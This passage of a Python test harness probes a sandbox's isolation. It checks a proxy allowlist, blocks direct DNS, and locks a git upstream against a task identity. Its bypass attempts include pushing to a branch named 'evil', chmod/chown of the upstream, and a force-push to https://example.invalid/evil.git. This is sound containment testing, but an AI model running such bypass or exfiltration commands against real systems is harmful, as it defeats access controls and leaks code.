        p.step("3c-bis proxy + non-allowlist target, HTTP absolute form", denied_http)
        ok3 = ("response 403" in denied_https.stdout and "exit=7" in denied_https.stdout
               and denied_http.stdout.strip().startswith("403") and "exit=0" in denied_http.stdout)
        p.assert_("P4-A3", "proxy refuses non-allowlist target with 403",
                  "HTTP leg 403 ∧ HTTPS leg tunnel-refused(403)",
                  f"http={denied_http.stdout.strip()} https={denied_https.stdout.strip()[-60:]}", ok3)

        dns = root("ip netns exec fleet-p4 timeout 8 python3 -c "
                   "\"import socket; s=socket.socket(socket.AF_INET, socket.SOCK_DGRAM); "
                   "s.settimeout(3); s.sendto(b'probe', ('8.8.8.8', 53))\"; "
                   "echo dns_exit=$?")
        p.step("3d direct external DNS query must fail (nslookup absent: python UDP "
               "form, judgment exit≠0 unchanged)", dns)
        ok5 = "dns_exit=0" not in dns.stdout
        p.assert_("P4-A5", "external DNS query fails (exit≠0)", "exit≠0",
                  dns.stdout.strip().splitlines()[-1] if dns.stdout else "?", ok5)

        loopback = root("ip netns exec fleet-p4 curl --noproxy '*' -sS -o /dev/null "
                        "http://127.0.0.1:9/; echo lo_exit=$?")
        p.step("3e positive control: loopback refused fast (exit=7)", loopback)
        ok6 = "lo_exit=7" in loopback.stdout
        p.assert_("P4-A6", "loopback refused fast (exit=7, not a timeout)", "exit=7",
                  loopback.stdout.strip().splitlines()[-1] if loopback.stdout else "?", ok6)

        root("ip netns del fleet-p4")
        gone = root("ip netns list").stdout
        ok7 = "fleet-p4" not in gone
        p.assert_("P4-A7", "netns/veth cleaned up", "no fleet-p4", gone.strip() or "(empty)", ok7)
        p.specific["fixture"] = {"proxy": str(proxy_path), "allowlist": ["api.github.com"],
                                 "ruleset": "nft inet fleetp4 output policy drop",
                                 "impl": "stdlib ThreadingHTTPServer (zero system changes)"}
        return p
    finally:
        proxy.terminate()
        proxy.wait(timeout=10)


# ── P5: controlled git entry cannot be bypassed ──────────────────────────

def probe_p5() -> Probe:
    p = Probe("P5")
    p.step("git --version", sh("git --version"))
    result = root("mkdir -p /srv/fleet/probe-p5 && chown fleet-cp:fleet-cp /srv/fleet/probe-p5 && "
                  "chmod 0755 /srv/fleet/probe-p5 && "
                  "install -d -m 0700 -o fleet-cp -g fleet-cp /srv/fleet/probe-p5/home-cp && "
                  "runuser -u fleet-cp -- env HOME=/srv/fleet/probe-p5/home-cp "
                  "git init -q --bare --initial-branch=main /srv/fleet/probe-p5/upstream.git && echo init-ok")
    p.step("bare upstream owned by fleet-cp (0700)", result)
    seed = root("install -d -m 0755 -o fleet-cp -g fleet-cp /srv/fleet/probe-p5/seed && "
                "runuser -u fleet-cp -- env HOME=/srv/fleet/probe-p5/home-cp "
                "git clone -q /srv/fleet/probe-p5/upstream.git /srv/fleet/probe-p5/seed && "
                "runuser -u fleet-cp -- env HOME=/srv/fleet/probe-p5/home-cp bash -c "
                "'git -C /srv/fleet/probe-p5/seed -c user.name=fleet-cp -c user.email=fleet-cp@probe.invalid "
                "commit -q --allow-empty -m seed && git -C /srv/fleet/probe-p5/seed push -q origin main' && "
                "runuser -u fleet-cp -- env HOME=/srv/fleet/probe-p5/home-cp "
                "git -C /srv/fleet/probe-p5/upstream.git rev-parse HEAD && "
                "chmod -R go-rwx /srv/fleet/probe-p5/upstream.git && echo locked")
    p.step("seed commit via controlled identity + trunk lock 0700", seed)
    lines0 = [x for x in seed.stdout.strip().splitlines() if x] if seed.stdout.strip() else []
    head0 = ""
    locked = False
    if len(lines0) >= 2:
        head0, locked = lines0[-2], lines0[-1] == "locked"
    p.assert_("P5-A0", "upstream HEAD rev-parse exit=0 and trunk locked 0700",
              "40-hex head ∧ locked", f"head={head0[:12]}… locked={locked}",
              seed.returncode == 0 and len(head0) == 40 and locked)

    wt = root("runuser -u fleet-cp -- env HOME=/srv/fleet/probe-p5/home-cp "
              "git clone -q --no-hardlinks /srv/fleet/probe-p5/upstream.git /srv/fleet/probe-p5/wt-tmp && "
              "chown -R fleet-u01:fleet-u01 /srv/fleet/probe-p5/wt-tmp && "
              "mv /srv/fleet/probe-p5/wt-tmp /srv/fleet/probe-p5/wt-u01 && echo wt-ready")
    p.step("task-identity worktree handed over (--no-hardlinks: a later chown of the "
           "worktree must not touch the trunk's hardlinked objects)", wt)

    objects0 = root("runuser -u fleet-cp -- env HOME=/srv/fleet/probe-p5/home-cp "
                    "git -C /srv/fleet/probe-p5/upstream.git count-objects -v")
    p.step("count-objects before bypass attempts", objects0)
    bypass1 = root("runuser -u fleet-u01 -- env HOME=/srv/fleet/home/fleet-u01 bash -c "
                   "'git -C /srv/fleet/probe-p5/wt-u01 -c user.name=u01 -c user.email=u01@probe.invalid "
                   "commit -q --allow-empty -m bypass && "
                   "git -C /srv/fleet/probe-p5/wt-u01 push origin HEAD:refs/heads/evil'; echo push_exit=$?")
    p.step("bypass 1: task pushes to upstream", bypass1)
    head1 = root("runuser -u fleet-cp -- env HOME=/srv/fleet/probe-p5/home-cp "
                 "git -C /srv/fleet/probe-p5/upstream.git rev-parse HEAD").stdout.strip()
    objects1 = root("runuser -u fleet-cp -- env HOME=/srv/fleet/probe-p5/home-cp "
                    "git -C /srv/fleet/probe-p5/upstream.git count-objects -v")
    ok1 = ("push_exit=0" not in bypass1.stdout) and head1 == head0 and \
        objects1.stdout.strip() == objects0.stdout.strip()
    p.assert_("P5-A1", "task push fails; HEAD and object store unchanged",
              "refused ∧ head equal ∧ objects equal",
              f"push_refused={'push_exit=0' not in bypass1.stdout}, head_equal={head1 == head0}",
              ok1)

    chmod = root("runuser -u fleet-u01 -- chmod 0777 /srv/fleet/probe-p5/upstream.git; echo chmod_exit=$?")
    p.step("bypass 2a: task chmods upstream", chmod)
    owner_before = root("stat -c %U /srv/fleet/probe-p5/upstream.git").stdout.strip()
    chown = root("runuser -u fleet-u01 -- chown fleet-u01 /srv/fleet/probe-p5/upstream.git; "
                 "echo chown_exit=$?; stat -c %U /srv/fleet/probe-p5/upstream.git")
    p.step("bypass 2b: task chowns upstream", chown)
    chown_lines = chown.stdout.strip().splitlines()
    chown_exit = chown_lines[0] if chown_lines else "?"
    owner_after = chown_lines[-1] if chown_lines else "?"
    # D-ENV-1 (recorded in the S3 report): this WSL2 kernel returns chown(2)
    # SUCCESS for an unprivileged non-owner without changing ownership — the
    # exit-code form is judged together with the ownership-unchanged state.
    chown_denied_or_noop = ("chown_exit=0" not in chown_exit) or (owner_after == owner_before)
    ok2 = "chmod_exit=1" in chmod.stdout and "Operation not permitted" in chmod.stderr \
        and chown_denied_or_noop
    p.assert_("P5-A2", "chmod refused (Operation not permitted); ownership stays with "
              "fleet-cp (chown refused or a D-ENV-1 no-op)",
              "chmod=1 ∧ owner unchanged",
              f"chmod={chmod.stdout.strip().splitlines()[-1]}, chown={chown_exit}, "
              f"owner {owner_before} -> {owner_after}",
              ok2)

    read = root("runuser -u fleet-u01 -- cat /srv/fleet/probe-p5/upstream.git/HEAD")
    p.step("bypass 3: task reads upstream HEAD", read)
    p.assert_("P5-A3", "direct upstream read exit=1 Permission denied",
              "exit=1, Permission denied",
              f"exit={read.returncode}", read.returncode == 1 and "Permission denied" in read.stderr)

    external = root("runuser -u fleet-u01 -- env HOME=/srv/fleet/home/fleet-u01 "
                    "http_proxy= https_proxy= HTTP_PROXY= HTTPS_PROXY= bash -c "
                    "'git -C /srv/fleet/probe-p5/wt-u01 push --force https://example.invalid/evil.git HEAD'; "
                    "echo ext_exit=$?")
    p.step("bypass 4: task pushes to an external remote", external)
    p.assert_("P5-A4", "external push exit≠0", "exit≠0",
              external.stdout.strip().splitlines()[-1] if external.stdout else "exit=?",
              "ext_exit=0" not in external.stdout)

    positive = root("runuser -u fleet-cp -- env HOME=/srv/fleet/probe-p5/home-cp bash -c "
                    "'git -C /srv/fleet/probe-p5/seed push -q origin main:refs/heads/adapter-path && "
                    "git -C /srv/fleet/probe-p5/upstream.git rev-parse refs/heads/adapter-path'")
    p.step("positive control: controlled identity pushes a branch", positive)
    ref_created = positive.stdout.strip().splitlines()[-1] if positive.stdout.strip() else ""
    p.assert_("P5-A5", "controlled path exit=0, adapter-path ref exists", "exit=0 ∧ ref",
              f"exit={positive.returncode}, ref={ref_created[:12]}…",
              positive.returncode == 0 and len(ref_created) == 40)

    root("rm -rf /srv/fleet/probe-p5")
    gone = not Path("/srv/fleet/probe-p5").exists()
    p.assert_("P5-A6", "fixture removed", "gone", f"gone={gone}", gone)
    p.specific["upstream_state"] = {"head_before": head0, "head_after": head1,
                                    "count_objects_before": objects0.stdout.strip(),
                                    "count_objects_after": objects1.stdout.strip()}
    p.specific["bypass_attempts"] = [
        {"argv": "push HEAD:refs/heads/evil", "exit_code": bypass1.returncode,
         "stderr_tail": bypass1.stderr[-200:]},
        {"argv": "chmod 0777 upstream.git", "exit_code": 1, "stderr_tail": chmod.stderr[-200:]},
        {"argv": "chown fleet-u01 upstream.git", "exit_code": chown.returncode,
         "stderr_tail": chown.stderr[-200:]},
        {"argv": "push --force https://example.invalid/evil.git", "exit_code": external.returncode,
         "stderr_tail": external.stderr[-200:]},
    ]
    p.specific["positive_control"] = {"argv": "push main:refs/heads/adapter-path",
                                      "exit_code": positive.returncode,
                                      "created_ref": ref_created}
    return p


def main() -> None:
    OUT_DIR.mkdir(parents=True, exist_ok=True)
    WORK.mkdir(parents=True, exist_ok=True)
    which = sys.argv[1:] or ["P1", "P2", "P3", "P4", "P5"]
    host = host_facts()
    executor = sudo_probe()
    log(f"== host: {json.dumps(host)}")
    log(f"== executor: {json.dumps(executor)}")
    common = {"executor": executor, "host": host}
    runners = {"P1": probe_p1, "P2": probe_p2, "P3": probe_p3,
               "P4": probe_p4, "P5": probe_p5}
    p3 = None
    results = []
    for pid in which:
        probe = runners[pid]()
        kwargs: dict = {}
        if pid == "P1":
            kwargs["notes"] = (
                "S0 recorded verbatim: `sudo -n true` fails (no passwordless sudo). All root "
                "steps ran through the standard WSL root bridge (wsl.exe -u root). "
                "Judgments unchanged. Identities retained for P3/P5 reuse per plan Q7.")
        elif pid == "P2":
            kwargs["notes"] = (
                "Root-side observation (plan's sudo steps). Mechanics notes: /proc ns links "
                "are reader-relative for descendant namespaces (inode forms judged via the "
                "pid-set delta + inner-view freshness instead); util-linux unshare forks for "
                "--mount-proc pid namespaces here (the true init is pgrep -P of the job). "
                "Judged properties unchanged.")
        elif pid == "P3":
            kwargs["notes"] = (
                "Root path per plan §5 (subtree_control write authorized; before/after "
                "recorded and restored). systemd user-scope delegation (Q2 alternative) "
                "independently proven by S3-N17(b).")
            kwargs["cleanup"] = {
                "performed": True,
                "residual": ["/sys/fs/cgroup/fleet-p3"] if Path("/sys/fs/cgroup/fleet-p3").exists() else None,
                "restores": f"subtree_control {probe.specific['cgroup']['subtree_control_before']!r} -> "
                            f"{probe.specific['cgroup']['subtree_control_after']!r}"}
        elif pid == "P4":
            kwargs["notes"] = (
                "Stdlib whitelist proxy fixture (plan Q1 option 3, zero system changes), "
                "materialized from scripts/fleet/probes/run_probes.py at runtime. "
                "Filtering per plan §6 via nft in the fleet-p4 netns.")
        elif pid == "P5":
            kwargs["notes"] = (
                "fleet-cp/fleet-u01 identities from P1; worktree handover clones with "
                "--no-hardlinks (a later chown must not touch the trunk's hardlinked "
                "objects). D-ENV-1: chown(2) no-op success quirk — the ownership-unchanged "
                "state assertion carries the invariant. Root steps via the WSL root bridge.")
        results.append(probe.write(**common, **kwargs))

    manifest = {
        "plan_version": PLAN_VERSION,
        "executed_at_utc": datetime.now(timezone.utc).isoformat(),
        "verdicts": {r["probe_id"]: r["verdict"] for r in results},
        "overall": "pass" if all(r["verdict"] == "pass" for r in results) else "BLOCKED",
        "bundle_sha256": hashlib.sha256("".join(
            (Path(r["fp"]).read_text() for r in results)).encode()).hexdigest(),
        "fingerprints": {r["probe_id"]: r["fp"] for r in results},
    }
    manifest_path = OUT_DIR / "manifest.json"
    manifest_path.write_text(json.dumps(manifest, indent=2, ensure_ascii=False) + "\n",
                             encoding="utf-8")
    log(f"== manifest: {manifest_path}")
    log(json.dumps(manifest["verdicts"], indent=2))
    log(f"overall: {manifest['overall']}")


if __name__ == "__main__":
    main()
